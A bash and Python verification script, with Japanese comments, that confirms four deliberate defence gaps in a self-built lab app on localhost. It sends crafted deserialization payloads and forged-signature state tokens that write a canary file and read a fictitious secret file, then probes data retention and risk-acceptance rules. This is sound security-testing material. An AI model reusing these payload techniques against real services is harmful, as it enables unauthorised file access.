#!/usr/bin/env bash
# 脆弱な main ブランチで、4つの観点の防御の欠如が実際に確認できることを確かめる（127.0.0.1 の演習環境専用）。
# 本スクリプトは実システムへの攻撃ではなく、自作の最小サンプルアプリ上での防御欠如の確認（defense-gap verification）。
# 到達の判定は、架空の /app/data/cache へ無害なカナリアの値を1つ書けるかどうかと、架空の秘密ファイル
# /app/data/demo_secret.txt の中身が応答に出るかどうかの2つだけで行う（シェル実行・外部送信は無い）。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-49280}"
BASE_URL="http://127.0.0.1:${PORT}"
STATE_KEY="${LAB_STATE_KEY:-lab-state-demo-key-change-me}"
OP_TOKEN="${LAB_OPERATOR_TOKEN:-tok_operator_demo}"
export BASE_URL STATE_KEY OP_TOKEN

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 40); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if printf '%s' "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-legacy-state-lab" and d.get("seed")=="legacy-state-v1" else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: jusnity-legacy-state-lab did not become ready on ${BASE_URL} (another service on this port?)" >&2
  exit 1
fi

# コンテナの中のファイルの有無。present（ある）／absent（無い）／error（確かめられない）を出力する。
# 判定用の Python は「ある＝0／無い＝3」を返し、それ以外（exec の失敗など）は error として扱う。
file_state() {  # $1 = /app/data からの相対パス
  local rc=0
  docker compose exec -T api python3 -c "import pathlib,sys; sys.exit(0 if pathlib.Path('/app/data/'+sys.argv[1]).is_file() else 3)" "$1" >/dev/null 2>&1 || rc=$?
  case "$rc" in
    0) echo present ;;
    3) echo absent ;;
    *) echo error ;;
  esac
}

canary_state() {  # $1 = カナリアのキー
  file_state "cache/$1.txt"
}

unscorable() {
  echo "ERROR: $1" >&2
  echo "Run this script from the lab directory against the Compose project that started the lab (no '-p')." >&2
  exit 2
}

if [[ "$(file_state demo_secret.txt)" == "error" ]]; then
  unscorable "'docker compose exec -T api python3' did not work in $(pwd); cannot inspect the api container"
fi

echo "=== [1] Layer 1 (safe_deserialization): the copy path restores non-form types with no allowlist ==="
CANARY1="rc1-$RANDOM$RANDOM"
CANARY2="rc2-$RANDOM$RANDOM"
export CANARY1 CANARY2
for c in "$CANARY1" "$CANARY2"; do
  case "$(canary_state "$c")" in
    absent) ;;
    present)
      echo "ERROR: canary file already present before the run (restart with 'docker compose down -v && docker compose up -d --build')" >&2
      exit 1 ;;
    *) unscorable "could not check canary ${c} before the run" ;;
  esac
done
python3 - <<'PY'
import base64, hashlib, hmac, json, os, sys, urllib.error, urllib.request

BASE, KEY = os.environ["BASE_URL"], os.environ["STATE_KEY"]
C1, C2 = os.environ["CANARY1"], os.environ["CANARY2"]
PREFIX = "LSF1."


def encode(tree):
    raw = json.dumps(tree, separators=(",", ":")).encode()
    return PREFIX + base64.urlsafe_b64encode(raw).decode().rstrip("=")


def sign(token):
    return hmac.new(KEY.encode(), token.encode(), hashlib.sha256).hexdigest()


def post_state(token, signature):
    req = urllib.request.Request(BASE + "/legacy/stations/next", method="POST",
                                 headers={"X-Legacy-State": token, "X-Legacy-State-Signature": signature})
    try:
        with urllib.request.urlopen(req, timeout=5) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")


def payload(canary):
    # 無害なカナリアの書き込みを行う型を、フォームの状態の入れ子として渡す
    return {"@type": "form.SearchState", "fields": {
        "area": "north",
        "paging": {"@type": "form.Paging", "fields": {"page": 1, "size": 2}},
        "probe": {"@type": "ops.CacheWrite", "fields": {"key": canary, "value": "ok"}},
    }}


# L1：正しく署名した状態でも、form 以外の型が復元の途中で動く（許可リストが無い）。
# 署名を正しく付けることで、署名の検証（層2）とは独立に、型の許可リストの有無だけを確かめる。
tok1 = encode(payload(C1))
st, _ = post_state(tok1, sign(tok1))
if st >= 500:
    sys.exit(f"FAIL: unexpected server error on a validly signed state (HTTP {st})")
print(f"  signed state with a non-form type (ops.CacheWrite) -> HTTP {st}")
PY
case "$(canary_state "$CANARY1")" in
  present) ;;
  absent)
    echo "FAIL: Layer 1 not reproduced (a validly signed non-form type did not write its canary)" >&2
    exit 1 ;;
  *) unscorable "could not check canary ${CANARY1}" ;;
esac
echo "REPRODUCED Layer 1: a non-form type ran during restore (no type allowlist); canary ${CANARY1} written"
python3 - <<'PY'
import base64, hashlib, hmac, json, os, sys, urllib.error, urllib.request

BASE, KEY = os.environ["BASE_URL"], os.environ["STATE_KEY"]
PREFIX = "LSF1."


def encode(tree):
    raw = json.dumps(tree, separators=(",", ":")).encode()
    return PREFIX + base64.urlsafe_b64encode(raw).decode().rstrip("=")


# 部品同梱の読み込み型（ops.Include）を area に入れると、架空の秘密ファイルの中身が応答に出る
tok = encode({"@type": "form.SearchState", "fields": {
    "area": {"@type": "ops.Include", "fields": {"path": "demo_secret.txt"}},
    "paging": {"@type": "form.Paging", "fields": {"page": 1, "size": 2}},
}})
sig = hmac.new(KEY.encode(), tok.encode(), hashlib.sha256).hexdigest()
req = urllib.request.Request(BASE + "/legacy/stations/next", method="POST",
                             headers={"X-Legacy-State": tok, "X-Legacy-State-Signature": sig})
try:
    with urllib.request.urlopen(req, timeout=5) as r:
        st, body = r.status, r.read().decode("utf-8", "replace")
except urllib.error.HTTPError as e:
    st, body = e.code, e.read().decode("utf-8", "replace")
if st != 200 or "DEMO-SECRET" not in body:
    sys.exit(f"FAIL: Layer 1 not reproduced (a validly signed ops.Include did not reflect the fictitious secret file; HTTP {st})")
print("REPRODUCED Layer 1: a validly signed ops.Include read the fictitious demo_secret.txt and its text came back in the response")
PY

echo "=== [2] Layer 2 (state_signature): the copy path accepts state without verifying the signature ==="
python3 - <<'PY'
import base64, json, os, sys, urllib.error, urllib.request

BASE = os.environ["BASE_URL"]
C2 = os.environ["CANARY2"]
PREFIX = "LSF1."


def encode(tree):
    raw = json.dumps(tree, separators=(",", ":")).encode()
    return PREFIX + base64.urlsafe_b64encode(raw).decode().rstrip("=")


def post_state(token, signature=None):
    headers = {"X-Legacy-State": token}
    if signature is not None:
        headers["X-Legacy-State-Signature"] = signature
    req = urllib.request.Request(BASE + "/legacy/stations/next", method="POST", headers=headers)
    try:
        with urllib.request.urlopen(req, timeout=5) as r:
            return r.status, json.loads(r.read().decode())
    except urllib.error.HTTPError as e:
        return e.code, None


# L2-a：form だけの状態を、署名なしで改ざんして送る（ページだけ変える）→ 受理される（署名を確かめていない）
benign = {"@type": "form.SearchState", "fields": {"area": "north", "paging": {"@type": "form.Paging", "fields": {"page": 1, "size": 2}}}}
st, body = post_state(encode(benign))
if st != 200 or not isinstance(body, dict) or body.get("page") != 2:
    sys.exit(f"FAIL: expected an unsigned benign state to be accepted (page advances), got HTTP {st} {body}")
print("  unsigned benign state accepted and page advanced (signature not verified)")

# L2-b：署名を偽造しても、form 以外の型のカナリアが書ける（署名の検証が無いので改ざんが通る）
attack = {"@type": "form.SearchState", "fields": {
    "area": "north",
    "paging": {"@type": "form.Paging", "fields": {"page": 1, "size": 2}},
    "probe": {"@type": "ops.CacheWrite", "fields": {"key": C2, "value": "ok"}},
}}
st, _ = post_state(encode(attack), "00" * 32)
if st >= 500:
    sys.exit(f"FAIL: unexpected server error on a forged-signature state (HTTP {st})")
print(f"  forged-signature state accepted (HTTP {st})")
PY
case "$(canary_state "$CANARY2")" in
  present) ;;
  absent)
    echo "FAIL: Layer 2 not reproduced (a forged-signature state did not reach the restore path)" >&2
    exit 1 ;;
  *) unscorable "could not check canary ${CANARY2}" ;;
esac
echo "REPRODUCED Layer 2: unsigned/forged state reaches restore (no signature verification); canary ${CANARY2} written"

echo "=== [3] Layer 3 (retention_separation): id image and license number kept in one row for 7 years ==="
RC_LICENSE="LAB-DL-RC$RANDOM$RANDOM"
RC_MEMBER_FILE="$(mktemp)"
trap 'rm -f "$RC_MEMBER_FILE"' EXIT
export RC_LICENSE RC_MEMBER_FILE
python3 - <<'PY'
import datetime as dt, json, os, sys, urllib.error, urllib.request

BASE = os.environ["BASE_URL"]
OP = os.environ["OP_TOKEN"]
LICENSE = os.environ["RC_LICENSE"]


def call(method, path, token=None, payload=None):
    data = json.dumps(payload).encode() if payload is not None else None
    req = urllib.request.Request(BASE + path, data=data, method=method)
    if token:
        req.add_header("Authorization", f"Bearer {token}")
    if data is not None:
        req.add_header("Content-Type", "application/json")
    try:
        with urllib.request.urlopen(req, timeout=5) as r:
            raw, st = r.read().decode("utf-8", "replace"), r.status
    except urllib.error.HTTPError as e:
        raw, st = e.read().decode("utf-8", "replace"), e.code
    try:
        return st, json.loads(raw) if raw else None
    except ValueError:
        return st, raw


st, m = call("POST", "/api/members", payload={
    "name": "検証 用一郎", "address": "東京都サンプル区9-9-9",
    "birth_date": "1990-01-01", "license_no": LICENSE})
if st != 201 or not isinstance(m, dict) or "token" not in m:
    sys.exit(f"FAIL: could not register a member for the retention probe (HTTP {st} {m})")
tok = m["token"]
with open(os.environ["RC_MEMBER_FILE"], "w", encoding="utf-8") as f:
    f.write(str(int(m["member_id"])))
st, _ = call("GET", "/api/me/id-image", tok)
if st != 200:
    sys.exit(f"FAIL: the member's id image is not available right after signup (HTTP {st})")
call("POST", "/api/me/rentals", tok, {"station_id": "st-n01"})
st, _ = call("POST", "/api/me/withdraw", tok)
if st != 200:
    sys.exit(f"FAIL: withdraw failed (HTTP {st})")

# 退会から 40 日後に保存期間の処理を動かす（画像は最大 30 日なら消えるはず）
as_of = (dt.datetime.now(dt.timezone.utc) + dt.timedelta(days=40)).isoformat()
st, r = call("POST", "/api/admin/retention/run", OP, {"as_of": as_of})
if st != 200:
    sys.exit(f"FAIL: retention run failed (HTTP {st} {r})")
print("  retention run at withdrawal+40 days completed")
PY
# この会員の行が退会40日後も画像ごと丸ごと残っていることを DB で直接確かめる（会員番号で引く）
RC_MEMBER="$(cat "$RC_MEMBER_FILE")"
if ! [[ "$RC_MEMBER" =~ ^[0-9]+$ ]]; then
  echo "FAIL: could not read the member id of the retention probe" >&2
  exit 1
fi
row="$(docker compose exec -T db psql -U postgres -d lab_portal -v ON_ERROR_STOP=1 -t -A -F '|' -c \
  "SELECT coalesce(id_image_path, 'NULL_PATH'), coalesce(license_no, 'NULL_LIC') FROM members WHERE member_id = ${RC_MEMBER};")" \
  || unscorable "could not query the db container"
state="${row%%|*}"
lic="${row#*|}"
if [[ -z "$row" || "$state" == "NULL_PATH" ]]; then
  echo "FAIL: the member withdrawn 40 days ago lost the image path or the row on main (unexpected)" >&2
  exit 1
fi
if [[ "$lic" != "$RC_LICENSE" ]]; then
  echo "FAIL: the license number is no longer on the member row 40 days after withdrawal on main (unexpected)" >&2
  exit 1
fi
case "$(file_state "$state")" in
  present) ;;
  absent)
    echo "FAIL: the id image was already deleted 40 days after withdrawal on main (unexpected)" >&2
    exit 1 ;;
  *) unscorable "could not check the id image file ${state}" ;;
esac
echo "REPRODUCED Layer 3: 40 days after withdrawal the id image (${state}) and the license number are still kept in one member row (7-year rule, no per-item separation)"

echo "=== [4] Layer 4 (risk_governance): a legacy component stays in use with an incomplete risk acceptance ==="
python3 - <<'PY'
import json, os, sys, urllib.error, urllib.request

BASE = os.environ["BASE_URL"]
OP = os.environ["OP_TOKEN"]


def call(method, path, token=None, payload=None):
    data = json.dumps(payload).encode() if payload is not None else None
    req = urllib.request.Request(BASE + path, data=data, method=method)
    if token:
        req.add_header("Authorization", f"Bearer {token}")
    if data is not None:
        req.add_header("Content-Type", "application/json")
    try:
        with urllib.request.urlopen(req, timeout=5) as r:
            return r.status, json.loads(r.read().decode() or "null")
    except urllib.error.HTTPError as e:
        return e.code, json.loads(e.read().decode() or "null")


st, comps = call("GET", "/api/admin/components", OP)
if st != 200:
    sys.exit(f"FAIL: could not read the component inventory (HTTP {st})")
legacy = next((c for c in comps["components"] if c["component"] == "legacy-state"), None)
if not legacy or not legacy["in_use"]:
    sys.exit(f"FAIL: expected the legacy component to be in use on main ({legacy})")
accs = legacy["risk_acceptances"]
compliant = [a for a in accs if a.get("expires_on") and (a.get("compensating_control") or "").strip()
             and a.get("approver_role") == "executive_board" and (a.get("approved_by") or "").strip()]
if compliant:
    sys.exit(f"FAIL: expected only incomplete risk acceptances on main, found a complete one ({compliant})")
print("  legacy-state is in use with no complete risk acceptance (no expiry / no compensating control / no executive approval)")

# 期限も代替措置も承認者も無いリスク受容を足せてしまう
st, r = call("POST", "/api/admin/risk-acceptances", OP, {"component": "legacy-state", "approver_role": "system_dept"})
if st != 201:
    sys.exit(f"FAIL: expected main to accept an incomplete risk acceptance (HTTP {st} {r})")
print("REPRODUCED Layer 4: an incomplete risk acceptance (no expiry / no compensating control / system-dept only) is accepted")
PY

echo "ALL DEFENSE-GAP REPRODUCTION CHECKS PASSED"
